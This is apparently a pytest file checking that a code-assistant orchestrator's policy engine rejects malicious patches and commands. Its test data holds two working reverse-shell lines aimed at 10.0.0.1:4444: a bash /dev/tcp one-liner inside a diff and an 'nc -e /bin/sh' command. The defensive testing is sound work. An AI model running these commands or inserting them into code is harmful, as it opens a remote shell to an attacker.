from __future__ import annotations

import pytest

from code_assist.orchestrator.policy import PolicyEngine, PolicyError


def test_policy_blocks_reverse_shell_like_patch_addition() -> None:
    pe = PolicyEngine()
    patch = (
        "diff --git a/src/x.py b/src/x.py\n"
        "new file mode 100644\n"
        "index 0000000..1111111\n"
        "--- /dev/null\n"
        "+++ b/src/x.py\n"
        "@@ -0,0 +1,2 @@\n"
        "+import os\n"
        "+os.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')\n"
    )
    with pytest.raises(PolicyError):
        pe.validate_patch_text(patch, task_type="bugfix")


def test_policy_blocks_malicious_command_patterns() -> None:
    pe = PolicyEngine()
    with pytest.raises(PolicyError):
        pe.validate_command(["nc", "-e", "/bin/sh", "10.0.0.1", "4444"], kind="gate")


